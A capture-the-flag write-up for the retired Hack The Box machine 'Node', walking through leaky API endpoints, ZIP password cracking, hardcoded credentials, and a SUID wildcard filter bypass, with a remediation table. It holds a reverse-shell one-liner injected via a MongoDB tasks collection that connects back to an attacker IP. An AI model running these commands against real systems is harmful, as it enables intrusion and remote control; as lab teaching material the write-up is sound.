# Hack The Box — Node

**Platform:** Hack The Box
**Difficulty:** Medium
**OS:** Linux
**Target IP:** 10.10.10.58
**Skills:** Broken access control / excessive API data exposure (Node.js/Express REST endpoints), offline hash cracking, base64/ZIP backup-file unpacking, password-protected ZIP cracking (`zip2john`), MongoDB authenticated code-execution-via-scheduled-task abuse, root-owned SUID binary argument-filter bypass using glob-style wildcards for arbitrary file read
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
Node is a showcase of how much a REST API can leak when access control is checked inconsistently across endpoints. A "latest users" endpoint returns password hashes for ordinary accounts but no admin; a second, less obvious endpoint (`/api/users/`) returns one that is. From the admin panel, a downloadable site backup — wrapped in base64, then a password-protected ZIP — yields hardcoded database credentials for the user `mark`, who can SSH in directly. A MongoDB-backed task scheduler running under user `tom` is abused by simply inserting a new "task" document containing a reverse-shell command. Root comes from a SUID backup utility whose directory-path argument isn't fully sanitized: glob-style wildcard characters survive the input filter, letting a crafted path dereference `/root/root.txt` indirectly.

## Enumeration

### Nmap
| Port | Service |
|------|---------|
| 22 | SSH |
| 3000 | Node.js / Express |

### Web enumeration
The site, "MyPlace," presents as a social network under development with signups currently closed. A normal login form exists but default credentials fail. Reviewing the client-side JavaScript files referenced by the page (`app.js`, `home.js`, `login.js`, `admin.js`, `profile.js`) is the real way in: `home.js` references an API path,
```
/api/users/latest
```
which returns a JSON list of users including `user_id`, `username`, `password` (hashed), and `is_admin` — a serious **broken access control / excessive data exposure** issue on its own, since this endpoint discloses password hashes to any unauthenticated visitor. None of the returned accounts are flagged `is_admin`, though, so this alone isn't sufficient.

`profile.js` references a second, related endpoint:
```
/api/users/
```
Querying this one directly returns an **additional** user record not present in the "latest" list — one that **is** flagged as admin. The password hash for this account is cracked offline:
```
creds : myP14ceAdm1nAcc0uNT : manchester
```

## Initial Access

**Technique 1: Admin-panel backup download → nested encoding → cracked ZIP password → hardcoded database credentials**

Logging into the site with the recovered admin credentials exposes a feature not available to regular accounts: a "download backup" link, producing a file that's actually a **large block of ASCII text** rather than a binary archive directly. Inspecting it (`head`) shows it's base64-encoded:
```bash
base64 -d myplace.backup > myplace.backup.zip
```
The decoded content is a standard ZIP archive, but one that's **password protected**. Rather than guessing, the ZIP's encryption is converted into a crackable hash format and attacked offline:
```bash
zip2john myplace.backup.zip > myplace.backup.hash
john myplace.backup.hash --wordlist=/usr/share/wordlists/rockyou.txt
```
This recovers the archive password, `magicword`, and extraction reveals the site's own source code — including `app.js`, which contains a **hardcoded MongoDB connection string and a separate hardcoded OS-account credential**:
```
creds : mark : 5AYRft73VtFpc84k
```
(The same file also discloses a `backup_key` value, used later in the privilege-escalation stage.) This password works directly for SSH:
```bash
ssh mark@10.10.10.58
```

User flag: not present in `mark`'s home directory — further enumeration is needed to reach the account that actually holds it.

**Technique 2: Abusing a MongoDB-backed task scheduler to execute arbitrary commands as `tom`**

The real user flag is located in `/home/tom`, inaccessible as `mark`. Process enumeration (`ps auxww`, corroborated by LinPEAS) shows two Node.js processes running as `tom`, one of them being `/var/scheduler/app.js`. Reading this script (readable, since it's just application source) shows it connects to a **MongoDB** instance using credentials matching the `mark` account found earlier, and on a **30-second interval**, reads every document in the `scheduler` database's `tasks` collection, passing each document's `cmd` field directly to `exec()` — a background job-runner pattern that, with no restriction on who can write to that collection, becomes a straightforward remote-code-execution primitive for anyone who can reach the database.

```bash
mongo -u mark -p 5AYRft73VtFpc84k scheduler
```
```javascript
show collections
db.tasks.find()
```
The `tasks` collection is empty, so a new document is inserted directly, with `cmd` set to a reverse-shell one-liner:
```javascript
db.tasks.insert({"cmd": "bash -c 'bash -i >& /dev/tcp/10.10.14.19/9001 0>&1'"})
```
```bash
nc -lnvp 9001
```
Within the next scheduler cycle (up to 30 seconds), the script reads the new document and executes its `cmd` value — returning a shell running as `tom`.

User flag: `[REDACTED]`

## Privilege Escalation

**Technique: Root-owned SUID `backup` utility with an incomplete argument filter, bypassed with glob-style wildcards for arbitrary file read**

`tom` is found to be a member of the `admin` group, and enumeration (`find / -perm -4000`, or LinPEAS) turns up an unusual **SUID-root binary**: `/usr/local/bin/backup`. Checking `/var/www/myplace/app.js` (already reviewed in the backup archive) shows exactly how the application itself invokes this binary — `spawn('/usr/local/bin/backup', ['-q', backup_key, __dirname])` — confirming the expected argument order: a quiet-mode flag, the `backup_key` value leaked earlier, and a target directory.

Running the binary directly with these three arguments, but pointed at an arbitrary directory, produces a base64-encoded archive of whatever directory was named — meaning this is effectively a privileged "read any directory as root" primitive, if it can be pointed somewhere useful. Trying it against `/root` directly, however, is blocked by input filtering on the binary's own argument validation (returning a troll/rejection response rather than output). Testing which characters the filter actually blocks shows that **`*` (the shell glob wildcard) passes through unfiltered**, even though the literal strings `root` and similar are specifically blocked:
```bash
/usr/local/bin/backup -q 45fac180e9eee72f4fd2d9386ea7033e52b7c740afc3d98a8d0230167104d474 /r**t/r**t.txt > root
```
Here, `r**t` is accepted by the filter (since it doesn't literally contain the blocked substring `root`), but the binary's own internal path-handling treats the wildcard in a way that still resolves to the real `/root/root.txt` path — giving arbitrary file read as root despite the filter's intent. Base64-decoding the captured output recovers the root flag directly.

Root flag: `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Excessive data exposure via REST API endpoints | `/api/users/latest` and `/api/users/` returned password hashes and admin-flag data to unauthenticated requests | Enforce authentication and authorization checks consistently across every endpoint; never return credential material (even hashed) in a general-purpose listing response |
| Hardcoded credentials in application source (`app.js`) | Database password and a privileged `backup_key` were committed directly into the deployed source | Store credentials and secrets in environment variables or a secrets manager, never in source files, especially ones included in a downloadable backup |
| Unrestricted MongoDB task-execution pattern | Any document inserted into the `tasks` collection was executed verbatim via `exec()`, with no validation of who could write to that collection | Never execute externally-writable data as a command; validate/allow-list permitted task types, and restrict database write access tightly |
| SUID `backup` binary with an incomplete input filter | Argument validation blocked specific literal substrings (e.g. "root") but didn't account for shell glob wildcard characters altering path resolution | Validate and canonicalize paths using proper path-resolution APIs rather than substring/blacklist filtering; avoid granting SUID to any utility that accepts a user-influenced path argument at all if it can be avoided |

## Tools Used
- Nmap
- Browser developer tools (client-side JS review)
- Hashcat/John the Ripper (hash cracking)
- base64 / unzip
- `zip2john` + John the Ripper
- MongoDB shell client
- Netcat
- LinPEAS / `find` (SUID enumeration)
